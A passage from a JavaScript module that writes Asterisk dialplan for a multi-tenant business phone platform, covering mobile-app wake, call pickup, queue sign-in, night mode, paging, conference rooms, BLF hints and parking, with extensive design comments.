 * group and queue that number is a member of. See wakeEntry.
 */
function renderMobileWake(tenant, { lines, groups, queues, queueMembers }) {
  if (!wakingApps()) return [];
  if (!lines.size) return [];

  const L = ['; ---- waking mobile apps ----', `[mobwake-${tenant.id}]`];

  for (const line of lines.values()) {
    // A line with a desk phone on it does not hold the caller for the app:
    // the desk phone rings at once and the app joins the call through its own
    // leg as soon as it registers (renderAppLegs). A line that is nothing but
    // the app has nothing else to ring, so it waits, with ringback, as before.
    L.push(...wakeEntry(tenant, line.number, [line], `on ${line.number}`, { waiting: !line.hasHandset }));
  }

  /*
   * Groups and queues need their own entries, keyed by their own number.
   *
   * A call that reaches a line through one of these never touches that line's
   * own extension, so the Gosub on it never runs: a ring group dials its
   * members' *handsets* (see lineTargets -- the group is not a number the
   * switch dials, it is a list of endpoints) and a queue's members are
   * devices in app_queue's own table. Both were dialling apps that were
   * asleep, from a dialplan that had a perfectly good wake context in it,
   * because nothing on either path called into it. A line with an app that
   * anybody reached through a group -- which is most of them, because that is
   * how a company answers its main number -- rang out every time.
   *
   * Keyed by the group's or queue's number in the same context as the
   * extensions, which is safe for the same reason the tenant context itself
   * is: all three are numbers dialled in one dialplan, so they were already
   * unique or the account had a bigger problem than push.
   */
  for (const g of groups) {
    const members = appsAmong(lines, storedNumbers(g.members));
    if (!members.length) continue;
    L.push(...wakeEntry(tenant, g.number, members, `in ${sanitize(g.name)}`, { waiting: true }));
  }
  for (const q of queues) {
    const members = appsAmong(lines, queueMembers(q.id));
    if (!members.length) continue;
    L.push(...wakeEntry(tenant, q.number, members, `agenting ${sanitize(q.name)}`, { waiting: false }));
  }

  // A line that has since lost its app, on a dialplan written before it did.
  // Gosub into an extension that does not exist fails the call with a warning
  // -- so a stale generated file would turn "this person no longer has the
  // app" into "nobody can call this person".
  L.push(
    'exten => _.,1,NoOp(no app installs on ${EXTEN} -- nothing to wake)',
    ' same => n,Return()',
    '',
  );
  L.push(...renderAppLegs(tenant, [...lines.values()].filter((l) => l.hasHandset)));
  return L;
}

/** The context an app beside a desk phone is dialled through. See renderAppLegs. */
const APP_LEG = (tenantId) => `mobleg-${tenantId}`;

/**
 * An app beside a desk phone: its own leg of the call, which waits for it.
 *
 * Both ring on every call, which is the point of the line. But the wake used
 * to hold the whole call while the app woke -- the desk phone included -- so
 * somebody at their desk heard nothing for up to MOBILE_WAKE_SECONDS on every
 * call, and for the whole of it whenever the phone in their pocket was off.
 * So a line with a handset dials the handset at once, and dials the app
 * through a Local channel into this context: the leg waits here for the app
 * to register and then rings it, while the desk phone is already ringing.
 * Whichever answers first takes the call and the Dial ends the other leg --
 * the wait included -- so a call answered at the desk never waits for the
 * phone at all.
 *
 * The wake itself is raised by the line's own entry in the wake context,
 * without waiting (see renderMobileWake). A wait that runs out says so, as
 * the line's would have (PushWakeMissed), and the leg ends; the desk phone is
 * still ringing.
 *
 * Keyed by the device id rather than the endpoint name: Asterisk ignores
 * dashes in an extension, and every endpoint name has them.
 */
function renderAppLegs(tenant, lines) {
  if (!lines.length) return [];
  const ticks = Math.max(1, Math.round(wakeSeconds() / WAKE_TICK));
  const L = [`[${APP_LEG(tenant.id)}]  ; an app that rings beside a desk phone`];
  for (const line of lines) {
    for (const app of line.apps) {
      L.push(
        `exten => ${app.id},1,NoOp(${line.number}: ringing ${app.sip} once it has registered)`,
        ' same => n,Set(PWTRY=0)',
        // For the phone rung below and nobody after it: its refusal is this leg's to pass on (renderDeclined).
        ' same => n,Set(_APP_BEHIND=1)',
        ` same => n(poll),GotoIf($["\${DEVICE_STATE(PJSIP/${app.sip})}"!="UNAVAILABLE"]?up)`,
        ' same => n,Set(PWTRY=$[${PWTRY} + 1])',
        ` same => n,GotoIf($[\${PWTRY} >= ${ticks}]?gaveup)`,
        ` same => n,Wait(${WAKE_TICK})`,
        ' same => n,Goto(poll)',
        ` same => n(gaveup),UserEvent(PushWakeMissed,PTenant: ${tenant.id},PExtId: ${line.id},PExten: ${line.number})`,
        ' same => n,Hangup()',
        // b() as on every other leg: the QoS record is the handset's own.
        ` same => n(up),Dial(PJSIP/${app.sip},,b(qospre-${tenant.id}^s^1))`,
        ' same => n,Hangup()',
        '',
      );
    }
  }
  return L;
}

/** The wake, called from the line that has apps on it. */
const wakeMobile = (tenant) => ` same => n,Gosub(mobwake-${tenant.id},\${EXTEN},1)`;

/**
 * Answering somebody else's ringing phone.
 *
 * Two codes, because an office needs both and they answer different
 * questions:
 *
 *   *8          the phone I can hear. Picks up anything ringing in a group I
 *               am a member of, and I do not need to know whose it is.
 *   **<ext>     that phone specifically, for when I do.
 *
 * *8 needs nothing but the endpoint's named groups, set in pjsip.conf. The
 * directed form is a dialplan pattern, and it deliberately uses PickupChan on
 * the endpoint rather than Pickup on the extension: Pickup() matches on the
 * *dialled* extension, so a call arriving on a DID that lands on a line is
 * invisible to it -- and a DID landing on a line is how most calls arrive.
 *
 * Rendered even for an account with no pickup groups. Directed pickup does
 * not need one, and **1001 doing nothing on an account that has not made a
 * group is a support call nobody can answer from the portal.
 */
function renderPickup(tenant) {
  const groups = db.prepare('SELECT * FROM pickup_groups WHERE tenant_id = ?').all(tenant.id);
  const L = ['; ---- call pickup ----'];

  if (groups.length) {
    L.push(
      `exten => *8,1,NoOp(group pickup by \${CHANNEL(endpoint)})`,
      // PickupChan with no argument is not a thing; Pickup with no argument
      // is the group form, and it is the one that reads the named groups.
      ' same => n,Pickup()',
      ' same => n,Hangup()',
      '',
    );
  } else {
    L.push(
      'exten => *8,1,NoOp(no pickup groups on this account)',
      ' same => n,Playback(pbx-invalid)',
      ' same => n,Hangup()',
      '',
    );
  }

  // Directed pickup, keyed on the endpoint rather than the extension.
  //
  // Every device on that line, because a person with a desk phone and a
  // softphone is one line ringing in two places, and picking up "their" call
  // has to reach whichever one is ringing. PickupChan takes a list.
  const exts = db
    .prepare(
      `SELECT e.number,
              (SELECT group_concat('PJSIP/' || d.sip_username, '&')
                 FROM devices d
                WHERE (d.extension_id = e.id OR d.hotdesk_extension_id = e.id) AND d.status = 'active') AS chans
         FROM extensions e
        WHERE e.tenant_id = ? AND e.status = 'active'
        ORDER BY e.number`,
    )
    .all(tenant.id);

  for (const e of exts) {
    if (!e.chans) continue;
    L.push(
      `exten => **${e.number},1,NoOp(directed pickup of ${e.number})`,
      // `p` makes the argument a list of channel *prefixes*, which is what a
      // PJSIP channel name is before Asterisk appends its unique suffix.
      // Without it nothing ever matches and directed pickup silently fails.
      ` same => n,PickupChan(${e.chans},p)`,
      ' same => n,Hangup()',
    );
  }
  L.push('');

  // One named group, rather than "any of mine".
  //
  // A receptionist covering the sales floor and the warehouse wants two keys,
  // not one that answers whichever rang first -- and `*8` alone cannot say
  // which, which is why a pickup group had a name and no number until a line
  // key needed to dial one.
  //
  // Built as a channel list rather than with Pickup()'s group form on purpose.
  // The group form intersects the caller's pickup groups with the ringing
  // phone's call groups, so it answers "any group I am in" and cannot be
  // narrowed to one of them. The members are known here, so the list is exact.
  const chanFor = new Map(exts.map((e) => [String(e.number), e.chans]));
  for (const g of groups) {
    const code = String(g.number ?? '').trim();
    if (!code) continue;
    const members = storedNumbers(g.members);
    const chans = members.map((n) => chanFor.get(String(n))).filter(Boolean).join('&');
    L.push(
      `exten => ${FEATURE_CODES.pickup_group}${sanitize(code)},1,NoOp(pickup: ${sanitize(g.name)})`,
      chans
        ? ` same => n,PickupChan(${chans},p)`
        : ` same => n,NoOp(${sanitize(g.name)} has no member with a handset)`,
      ' same => n,Hangup()',
      '',
    );
  }

  // Anything ringing anywhere on the account.
  //
  // Its own code rather than a wider `*8`, because a pickup group is a
  // statement about who covers whom and quietly widening it to the building
  // would answer calls people had deliberately arranged not to be able to
  // answer. Whoever presses this has asked for exactly that.
  //
  // Scoped by the endpoint naming convention -- every device on this account
  // is `<slug>-something` -- which is the tenancy boundary here. A pickup that
  // reached another customer's call would be the worst bug on the platform.
  const everyone = exts.map((e) => e.chans).filter(Boolean).join('&');
  L.push(
    `exten => ${FEATURE_CODES.pickup_company},1,NoOp(company-wide pickup on ${sanitize(tenant.slug)})`,
    everyone
      ? ` same => n,PickupChan(${everyone},p)`
      : ' same => n,NoOp(no handsets on this account)',
    ' same => n,Hangup()',
    '',
  );

  return L;
}

/**
 * Signing in and out of a queue.
 *
 * The same shape as a ring group's, and a different mechanism underneath: a
 * queue has real agents, so this pauses and unpauses one rather than editing a
 * list. Asterisk keeps that state itself, which is the right place for it --
 * a config sync must not put somebody back on the phones because a file was
 * rewritten.
 *
 * Two forms of the code again. `*48<queue>` is what somebody types; the
 * per-person `*48<queue>*<extension>` form is what a key uses, because a lamp
 * needs a hint and a hint cannot say "whoever is calling".
 */
function renderQueueSignIn(tenant, queues) {
  const L = [];
  const agentsOf = db.prepare(
    `SELECT e.number FROM queue_members m
       JOIN extensions e ON e.id = m.extension_id
      WHERE m.queue_id = ? AND e.status = 'active'
      ORDER BY m.position, e.number`,
  );

  for (const q of queues) {
    const members = agentsOf.all(q.id).map((r) => String(r.number));
    if (!members.length) continue;

    L.push(
      `exten => ${FEATURE_CODES.queue_toggle}${q.number},1,NoOp(sign in/out of ${sanitize(q.name)})`,
      ` same => n,Goto(${FEATURE_CODES.queue_toggle}${q.number}*\${CALLERID(num)},1)`,
      '',
    );

    for (const m of members) {
      const code = `${FEATURE_CODES.queue_toggle}${q.number}*${m}`;
      const state = `Custom:queue-${tenant.id}-${q.number}-${m}`;
      // The queue's members are the line's *devices* -- see ast_queue_members
      // in schema.sql, one row per handset -- so signing a person out pauses
      // every one of them, and the first one's state is the person's. This
      // used to name an endpoint after the extension, which the queue had
      // never been given, so the key answered "logged off" and paused nobody.
      //
      // The devices the queue *has*: the view leaves out an app on Do Not
      // Disturb (see ringable), and pausing a handset the queue was never
      // given answers NOTFOUND rather than pausing anything.
      const ifaces = ringingDevices(tenant.id, m).map((s) => `PJSIP/${s}`);
      if (!ifaces.length) {
        L.push(
          `exten => ${code},1,NoOp(${m} has no handset to sign in or out of ${sanitize(q.name)})`,
          ' same => n,Answer()',
          ' same => n,Playback(pbx-invalid)',
          ' same => n,Hangup()',
          `exten => ${code},hint,${state}`,
          '',
        );
        continue;
      }
      const paused = `\${QUEUE_MEMBER(${tenant.slug}-${q.number},paused,${ifaces[0]})}`;
      L.push(
        `exten => ${code},1,NoOp(${m} signing in or out of ${sanitize(q.name)})`,
        ' same => n,Answer()',
        // QUEUE_MEMBER(...,paused) is the switch's own answer, so this reads
        // the state rather than keeping a second copy that can disagree.
        //
        // By the queue's name on the switch, `<account>-<number>`. These used
        // the bare number, which names no queue, so the key paused nobody.
        ` same => n,GotoIf($["${paused}" = "1"]?in)`,
        ...ifaces.map((iface) => ` same => n,PauseQueueMember(${tenant.slug}-${q.number},${iface},,${PAUSE_REASONS.logged_out})`),
        // Said, and the lamp turned, only once the queue agrees.
        ` same => n,GotoIf($["${paused}" != "1"]?notdone)`,
        ` same => n,Set(DEVICE_STATE(${state})=NOT_INUSE)`,
        ' same => n,Playback(agent-loggedoff)',
        ' same => n,Hangup()',
        ...ifaces.map((iface, i) => ` same => n${i === 0 ? '(in)' : ''},UnpauseQueueMember(${tenant.slug}-${q.number},${iface})`),
        ` same => n,GotoIf($["${paused}" != "0"]?notdone)`,
        ` same => n,Set(DEVICE_STATE(${state})=INUSE)`,
        ' same => n,Playback(agent-loginok)',
        ' same => n,Hangup()',
        ' same => n(notdone),Playback(beeperr&im-sorry&please-try-again)',
        ' same => n,Hangup()',
        `exten => ${code},hint,${state}`,
        '',
      );
    }
  }
  return L;
}

/**
 * The night switch, on a key.
 *
 * The portal has been able to do this over AMI for a while -- somebody closing
 * early presses a button on a screen. The screen is not where they are: they
 * are at the front desk with their coat on, and the button they want is on the
 * phone.
 *
 * Writes exactly the same database key the AMI path writes and the business
 * hours block reads, so the two cannot disagree about what "closed" means.
 * Three states, not two: `auto` deletes the key and hands the decision back to
 * the schedule, which is what somebody wants on a Monday morning after
 * closing early on Friday.
 */
function renderNightSwitch(tenant) {
  const key = `nightmode/tenant-${tenant.id}`;
  const state = `Custom:night-${tenant.id}`;
  return [
    `exten => ${FEATURE_CODES.night_mode},1,NoOp(night switch for ${sanitize(tenant.name)})`,
    ' same => n,Answer()',
    ` same => n,GotoIf($["\${DB(${key})}" = "closed"]?open)`,
    ` same => n,Set(DB(${key})=closed)`,
    ` same => n,Set(DEVICE_STATE(${state})=INUSE)`,
    // "The office is closed" -- the closest stock prompt, and it says what
    // happened rather than reading back a setting.
    ' same => n,Playback(vm-goodbye)',
    ' same => n,Hangup()',
    ' same => n(open),NoOp(back to the schedule)',
    // Deleted rather than set to "open", so tomorrow follows the business
    // hours again instead of being held open all weekend by last night.
    ` same => n,Set(DB_DELETE(${key})=)`,
    ` same => n,Set(DEVICE_STATE(${state})=NOT_INUSE)`,
    ' same => n,Playback(vm-goodbye)',
    ' same => n,Hangup()',
    `exten => ${FEATURE_CODES.night_mode},hint,${state}`,
    '',
  ];
}

/**
 * The two headers that tell a handset to answer a page itself.
 *
 * A Gosub run on each outgoing leg, not on the caller's, and that is the whole
 * point. These used to be written with SIPAddHeader, which is wrong twice
 * over:
 *
 *   SIPAddHeader belongs to chan_sip, and chan_sip was removed in Asterisk 21.
 *   On 21, 22 and anything after, the page answers the caller and then dies on
 *   "No application 'SIPAddHeader'" -- so the phones never ring at all and the
 *   log says nothing about paging.
 *
 *   chan_pjsip's replacement, PJSIP_HEADER(add), applies to the channel it is
 *   set on. Setting it on the caller adds headers to the caller's own leg,
 *   where no handset will ever read them. The header has to be put on each
 *   paged channel before its INVITE goes out, which is what Page()'s and
 *   Dial()'s `b(...)` pre-dial handler is for.
 *
 * `\;` because a bare semicolon starts a comment in an Asterisk config file.
 * Unescaped, the parser cut the line at `broadworks.net>` and the rest -- the
 * `answer-after=0` that is the entire instruction -- was silently dropped,
 * leaving a Call-Info header that means nothing. Asterisk logged one warning
 * about a missing parenthesis and carried on, so the only visible symptom was
 * Polycom and Cisco handsets ringing instead of answering.
 *
 * Both headers, because handsets disagree about which one they read: Yealink,
 * Grandstream, Algo and CyberData take Alert-Info; Polycom and Cisco want
 * Call-Info with answer-after. Sending both costs nothing and is the
 * difference between paging that works on the whole estate and paging that
 * works on the phones somebody happened to test.
 */
const PAGE_HEADERS = (tenantId) => `page-headers-${tenantId}`;

function renderPageHeaders(tenant) {
  return [
    `[${PAGE_HEADERS(tenant.id)}]  ; auto-answer headers, added to each paged handset's own leg`,
    'exten => s,1,Set(PJSIP_HEADER(add,Alert-Info)=Ring Answer)',
    ' same => n,Set(PJSIP_HEADER(add,Call-Info)=<sip:broadworks.net>\\;answer-after=0)',
    // What happened to the audio on this leg, recorded when it ends -- the
    // same handler every called phone gets, with the direction marked as a
    // page so the row is kept even when no packet flowed and stays out of
    // the quality report. Set on this channel alone (no underscores): the
    // pager's own direction is inherited and must not be overwritten there.
    // A silent page used to be diagnosable only with `pjsip set logger on`
    // at the console during a page; now the paging group shows, per phone,
    // how many packets went each way and where they went.
    ' same => n,Set(CALL_DIRECTION=page)',
    ` same => n,Set(CHANNEL(hangup_handler_push)=qos-${tenant.id},s,1)`,
    ` same => n,Gosub(redirpre-${tenant.id},s,1)`,
    ' same => n,Return()',
    '',
    // One paged phone's own call, started by the pager's leg -- see
    // renderPaging. ARG1 the device, ARG2 the group, ARG3 skip a busy phone.
    // A phone already on a call is skipped when the group says
    // so, and one that is not registered is never dialled: its Originate
    // would only hold a channel for the ring time and fail.
    `[${PAGE_CALL(tenant.id)}]  ; starts one paged phone's own call`,
    'exten => s,1,Set(PAGEDEV=${DEVICE_STATE(${ARG1})})',
    ' same => n,ExecIf($["${PAGEDEV}" = "UNAVAILABLE"]?Return())',
    // Anchored: NOT_INUSE, the idle state, contains INUSE.
    ' same => n,ExecIf($[${ARG3} & ${REGEX("^(INUSE|BUSY|RINGING|RINGINUSE|ONHOLD)$" ${PAGEDEV})}]?Return())',
    // Asynchronous, so every phone is rung at once and the pager is not held
    // while one of them answers. b() puts the auto-answer headers on the
    // phone's own leg before its INVITE goes out; v() hands the new channel
    // the page it belongs to, because an originated channel inherits nothing.
    ` same => n,Originate(\${ARG1},exten,${PAGE_LISTEN(tenant.id)},s,1,20,` +
      `ab(${PAGE_HEADERS(tenant.id)}^s^1)` +
      'v(PAGER=${PAGER}^PAGEID=${PAGEID}^PAGEGROUP=${ARG2}))',
    ' same => n,Return()',
    '',
    // Where a paged phone's call goes once it answers. It listens to the
    // pager's own channel -- ChanSpy, not a conference: every phone is its
    // own call, and nothing mixes them. u: the pager by unique id, one exact
    // channel. E: end when the pager hangs up. o: only what the pager says,
    // not what the pager hears. q: no beep, no channel name read out. No w:
    // a page is one-way, and nothing this phone sends reaches anybody.
    `[${PAGE_LISTEN(tenant.id)}]  ; a paged phone, answered, listening to the pager`,
    // Answered after the pager had already gone: nothing to listen to.
    'exten => s,1,ExecIf($[!${CHANNEL_EXISTS(${PAGEID})}]?Hangup())',
    // Counted once answered, so a phone that rings and never answers cannot
    // hold a page open after everybody who did answer has hung up.
    ' same => n,Set(GROUP(page)=${PAGEID})',
    ` same => n,Set(CHANNEL(hangup_handler_push)=${PAGE_OVER(tenant.id)},s,1)`,
    ' same => n,ChanSpy(${PAGEID},quEo)',
    ' same => n,Hangup()',
    '',
    // The pager's side, after every phone has been rung: wait for the first
    // to answer, play the tone if the group has one, then hold the line open
    // while the pager speaks. A page nobody answers ends with the error tone
    // rather than leaving the pager talking to nobody.
    `[${PAGE_WAIT(tenant.id)}]  ; the pager's leg while the page is on`,
    'exten => s,1,Set(PAGETRIES=0)',
    ' same => n(check),GotoIf($[${GROUP_COUNT(${PAGEID}@page)} > 0]?open)',
    ' same => n,Set(PAGETRIES=$[${PAGETRIES} + 1])',
    ' same => n,GotoIf($[${PAGETRIES} > 60]?nobody)',
    ' same => n,Wait(0.25)',
    ' same => n,Goto(check)',
    ' same => n(open),ExecIf($[${ARG1}]?Playback(beep))',
    ' same => n,Wait(3600)',
    ' same => n,Return()',
    ' same => n(nobody),NoOp(page ${PAGEID}: no phone answered within 15 seconds)',
    ' same => n,Playback(beeperr)',
    ' same => n,Return()',
    '',
    `[${PAGE_OVER(tenant.id)}]  ; runs when a paged handset hangs up`,
    // GROUP_COUNT still counts this channel -- it is in its hangup handler,
    // not gone -- so 1 means no other answered handset is left in the page.
    // The pager may already be gone (they hung up first, and ChanSpy's E
    // ended every listening phone, which is what brought us here), so it is
    // checked for before it is hung up: SoftHangup on a channel that does not
    // exist is a warning per page in the log for nothing.
    'exten => s,1,NoOp(paged handset hung up -- ${GROUP_COUNT(${PAGEID}@page)} left in page ${PAGEID})',
    ' same => n,ExecIf($[${GROUP_COUNT(${PAGEID}@page)} <= 1 & ${CHANNEL_EXISTS(${PAGER})}]?SoftHangup(${PAGER}))',
    ' same => n,Return()',
    '',
  ];
}

/** The context each paged handset's hangup runs, per account. */
const PAGE_OVER = (tenantId) => `page-over-${tenantId}`;
/** Starts one paged phone's own call. */
const PAGE_CALL = (tenantId) => `page-call-${tenantId}`;
/**
 * Conference rooms (G32): a number that puts everybody who dials it into one
 * ConfBridge.
 *
 * Everything is set on the call with CONFBRIDGE() rather than in a profile in
 * confbridge.conf, so an account without a room changes no file at all and
 * one with rooms changes only its own context. The PIN is asked for here,
 * three tries, rather than by ConfBridge itself, because there are two: the
 * host's PIN marks the host (and is the one "wait for host" waits for), the
 * other lets anybody in. A room with neither is open to whoever dials it.
 */
export function renderConferences(tenant) {
  let rooms;
  try {
    rooms = db.prepare('SELECT * FROM conference_rooms WHERE tenant_id = ? ORDER BY number').all(tenant.id);
  } catch (err) {
    // A database the portal has not migrated yet: no rooms to write.
    if (/no such table/.test(err.message)) return [];
    throw err;
  }
  const L = [];
  for (const r of rooms) {
    const number = sanitize(r.number);
    const bridge = `t${tenant.id}-conf-${r.id}`;
    if (r.status !== 'active') {
      L.push(`exten => ${number},1,NoOp(Conference room ${sanitize(r.name)} is switched off)`, ' same => n,Answer()', ' same => n,Playback(ss-noservice)', ' same => n,Hangup()', '');
      continue;
    }
    // null is "there is a PIN and it cannot be read" (a changed key, a
    // damaged row). That closes the room: reading it as "no PIN" would open
    // a protected room to anybody who dials it.
    const digits = (enc) => {
      if (!enc) return '';
      try {
        return String(decrypt(enc)).replace(/\D/g, '') || null;
      } catch {
        return null;
      }
    };
    const pin = digits(r.pin);
    const host = digits(r.host_pin);
    if (pin === null || host === null) {
      L.push(
        `exten => ${number},1,NoOp(WARNING conference room ${sanitize(r.name)}: its PIN cannot be read -- room closed until it is set again)`,
        ' same => n,Answer()',
        ' same => n,Playback(ss-noservice)',
        ' same => n,Hangup()',
        '',
      );
      continue;
    }
    const max = Math.max(2, Math.min(100, Number(r.max_members) || 20));
    L.push(
      `exten => ${number},1,NoOp(Conference room ${sanitize(r.name)})`,
      countHop(tenant),
      ' same => n,Answer()',
      ' same => n,Set(CONF_TRIES=0)',
    );
    if (pin || host) {
      L.push(
        ' same => n(pin),Read(CONF_PIN,conf-getpin,10,,1,10)',
        ...(host ? [` same => n,GotoIf($["\${CONF_PIN}" = "${host}"]?host)`] : []),
        // A room with a host PIN and no guest PIN: a guest just presses #.
        ...(pin ? [` same => n,GotoIf($["\${CONF_PIN}" = "${pin}"]?guest)`] : [' same => n,GotoIf($["${CONF_PIN}" = ""]?guest)']),
        ' same => n,Set(CONF_TRIES=$[${CONF_TRIES} + 1])',
        ' same => n,Playback(conf-invalidpin)',
        ' same => n,GotoIf($[${CONF_TRIES} < 3]?pin)',
        ' same => n,Hangup()',
      );
    } else {
      L.push(' same => n,Goto(guest)');
    }
    L.push(
      ' same => n(host),Set(CONFBRIDGE(user,admin)=yes)',
      ' same => n,Set(CONFBRIDGE(user,marked)=yes)',
      ' same => n,Goto(join)',
      // Without a host PIN nobody could ever be the host, so "wait for host"
      // only applies where there is one.
      ` same => n(guest),Set(CONFBRIDGE(user,wait_marked)=${r.wait_for_host && host ? 'yes' : 'no'})`,
      ` same => n,Set(CONFBRIDGE(user,end_marked)=no)`,
      ` same => n(join),Set(CONFBRIDGE(bridge,max_members)=${max})`,
      // Said outright rather than left to confbridge.conf's defaults, which
      // on this platform were written for paging (quiet, no music).
      ' same => n,Set(CONFBRIDGE(user,quiet)=no)',
      ' same => n,Set(CONFBRIDGE(user,announce_only_user)=yes)',
      ' same => n,Set(CONFBRIDGE(user,dtmf_passthrough)=no)',
      ` same => n,Set(CONFBRIDGE(user,announce_user_count)=${r.announce_count ? 'yes' : 'no'})`,
      ' same => n,Set(CONFBRIDGE(user,music_on_hold_when_empty)=yes)',
      ` same => n,ConfBridge(${bridge})`,
      ' same => n,Hangup()',
      '',
    );
  }
  return L;
}

/** Where a paged phone's answered call listens to the pager. */
const PAGE_LISTEN = (tenantId) => `page-listen-${tenantId}`;
/** The pager's side while the page is on. */
const PAGE_WAIT = (tenantId) => `page-wait-${tenantId}`;

/**
 * One-way announcement to a set of desk phones.
 *
 * Each phone gets its own call, which listens to the pager -- see the comment
 * in the loop below. What makes it a page rather than a call is:
 *
 *   the auto-answer headers above, which tell the handset to answer itself
 *   rather than ring. A phone that has not been configured to obey them just
 *   rings, which is the other usual reason "paging does not work" -- the
 *   dialplan is fine and the phone was never told.
 *
 *   one-way audio. A phone's call only listens, so an open microphone in
 *   somebody's office is never broadcast to the building.
 */
function renderPaging(tenant) {
  const groups = db.prepare('SELECT * FROM paging_groups WHERE tenant_id = ?').all(tenant.id);
  if (!groups.length) return [];

  const L = ['; ---- paging groups ----'];
  for (const g of groups) {
    const members = storedNumbers(g.members);
    // Every handset on every member line -- see lineDevices. A member with
    // no handset contributes nothing, and is named so nobody wonders why the
    // warehouse did not hear the page.
    //
    // No app wake here, unlike a ring group or a queue, and that is a
    // decision rather than an oversight: a page is an announcement into a
    // room, and holding the person speaking for eight seconds while a phone
    // in somebody's pocket wakes up is not a page. An app that happens to be
    // registered is paged like any other handset; one that is asleep is not.
    //
    // Every handset on the line, and every app but one whose own Do Not
    // Disturb is on: a page arrives on the phone as a call, and Do Not
    // Disturb is how somebody said that phone is not to ring.
    const pageable = (m) => devicesOnLine(tenant.id, m).filter((d) => !silenced(d)).map((d) => d.sip_username);
    const silent = members.filter((m) => !pageable(m).length);
    const devices = [...new Set(members.flatMap(pageable))];

    L.push(`exten => ${g.number},1,NoOp(Paging ${sanitize(g.name)})`);
    for (const m of silent) L.push(` same => n,NoOp(member ${m} has no handset to page)`);
    if (!devices.length) {
      // An empty group is a number that answers and does nothing. Say so.
      L.push(
        ` same => n,NoOp(paging group ${sanitize(g.name)} has no members${silent.length ? ' with a handset' : ''})`,
        ' same => n,Playback(pbx-invalid)',
        ' same => n,Hangup()',
        '',
      );
      continue;
    }

    /*
     * One call per phone, and no conference.
     *
     * A page used to be Page(), which rings every phone and bridges whoever
     * answers into one ConfBridge with the pager. A page is one-way: the
     * phones only listen. So nothing needs mixing, and a conference was
     * machinery -- decoding and re-encoding every leg, a bridge every phone
     * had to join -- standing between the pager's voice and the rooms.
     *
     * Now the pager's own leg starts a separate call to each phone
     * (page-call, Originate, asynchronous so all ring at once), and each
     * phone, once it answers, listens to the pager's channel directly
     * (page-listen, ChanSpy on the pager's unique id). Nothing a paged phone
     * sends goes anywhere: it is one-way by construction, so the group's old
     * two-way setting no longer applies. The pager's own phone is never
     * paged, even when its line is a member.
     *
     * Both ends still end the page. The pager hanging up ends every phone's
     * call (ChanSpy's E). The last answered phone hanging up ends the
     * pager's (page-over, counting only phones that answered).
     */
    L.push(
      ' same => n,Answer()',
      ' same => n,Set(PAGER=${CHANNEL})',
      ' same => n,Set(PAGEID=${UNIQUEID})',
      ...devices.map(
        (d) =>
          ` same => n,GosubIf($["\${CHANNEL(endpoint)}" != "${d}"]?${PAGE_CALL(tenant.id)},s,1(PJSIP/${d},${g.id},${g.skip_busy ? 1 : 0}))`,
      ),
      ` same => n,Gosub(${PAGE_WAIT(tenant.id)},s,1(${g.announce ? 1 : 0}))`,
      ' same => n,Hangup()',
      '',
    );
  }
  return L;
}

/**
 * What a BLF key on somebody's phone is actually watching.
 *
 * A hint is how Asterisk publishes "is this line busy". Nothing generated
 * here was one, so a handset that subscribed to 1001 was answered "no such
 * extension" and the key stayed dark for ever -- whatever the phone was
 * provisioned with, and with nothing in any log to say the subscription had
 * been refused. Every BLF key on the platform was decoration.
 *
 * The hint names *every* device on the line, because a person with a desk
 * phone and a softphone is one line ringing in two places: watching only the
 * first shows them free while they are talking on the second.
 *
 * Emitted in the tenant's own context, which is where the endpoints are, so
 * one account's key cannot watch another account's extension -- a subscription
 * is resolved in the subscriber's context.
 *
 * The hint sits at the `hint` priority beside the extension's own priority 1,
 * which is how Asterisk keeps the two apart: dialling 1001 still runs the
 * dialplan, and subscribing to 1001 reads this.
 */
function renderHints(tenant) {
  const lines = db
    .prepare(
      `SELECT e.number, e.display_name,
              (SELECT group_concat('PJSIP/' || d.sip_username, '&')
                 FROM devices d
                WHERE (d.extension_id = e.id OR d.hotdesk_extension_id = e.id) AND d.status = 'active') AS devices
         FROM extensions e
        WHERE e.tenant_id = ? AND e.status = 'active'
        ORDER BY e.number`,
    )
    .all(tenant.id);

  const L = ['; ---- what a BLF key can watch ----'];
  let published = 0;
  for (const line of lines) {
    // A line with no handset has no device state to publish. A hint naming
    // nothing is worse than no hint: it resolves, and reports the line
    // permanently idle -- so a virtual line or an unassigned extension would
    // show as free on every phone watching it, for ever.
    if (!line.devices) continue;
    L.push(`exten => ${line.number},hint,${line.devices}  ; ${sanitize(line.display_name)}`);
    published++;
  }
  if (!published) {
    L.push('; No line on this account has a handset, so there is nothing to watch.');
  }
  L.push('');
  return L;
}

/**
 * Putting a call down somewhere and collecting it elsewhere.
 *
 * Almost none of this is dialplan, and that is the correction. The park
 * extension and every slot are registered by res_parking itself, into the
 * context named by the lot -- which is this tenant's -- the moment
 * res_parking.conf is loaded. See renderParkingConf.
 *
 * This file used to write them too, and the result was worse than a
 * duplicate. res_parking refuses to build a lot whose extensions are already
 * owned by somebody else: the park extension is checked against the running
 * dialplan, and an extension registered by pbx_config -- which is what an
 * entry in extensions.conf is -- fails that check with "already owned by
 * pbx_config". A slot is stricter still, and its failure is not even logged.
 *
 * And the failure is not confined to the lot that caused it. res_parking
 * builds its lots in one pass, and one refusal aborts the pass and removes
 * the extensions of every lot it had already built -- "Previously configured
 * lot extensions were removed and can not be safely restored". One account's
 * parking taking down parking for every account on the switch is the sort of
 * thing that gets diagnosed as "parking has never worked here".
 *
 * So res_parking owns parking, and what is left for the dialplan is the one
 * thing it does not create: where a call goes when nobody collects it.
 */
function renderParking(tenant) {
  const lots = db.prepare('SELECT * FROM park_groups WHERE tenant_id = ?').all(tenant.id);
  if (!lots.length) return [];

  const L = ['; ---- call parking ----'];
  for (const lot of lots) {
    const name = parkingLotName(lot);
    const last = lot.start_slot + lot.slots - 1;
    // Written down because the numbers are invisible otherwise: nothing in
    // this file defines them, and somebody reading the dialplan to find out
    // what 71 does has to be told where to look.
    L.push(
      `; ${sanitize(lot.name)}: dial ${lot.park_ext} to park, ${lot.start_slot}-${last} to collect.`,
      `; Both are registered by res_parking as lot ${name} -- see res_parking.conf.`,
      `; Deliberately not written here: an extension owned by this file makes`,
      '; res_parking refuse the lot, and that refusal takes every other',
      '; account\'s parking with it. `core show hints` lists the slots.',
      '',
    );

    if (lot.return_type !== 'origin') {
      L.push(
        `; Left too long, it goes to [${parkTimeoutContext(lot)}] -- at the`,
        '; bottom of this file, because it is a context of its own.',
        '',
      );
    }
  }
  return L;
}

/**
 * Where a call left parked too long goes, when it is not going back to
 * whoever parked it.
 *
 * One context per lot, holding one `s`. That is not tidiness: `s` is the only
 * extension res_parking will reliably reach here.
 *
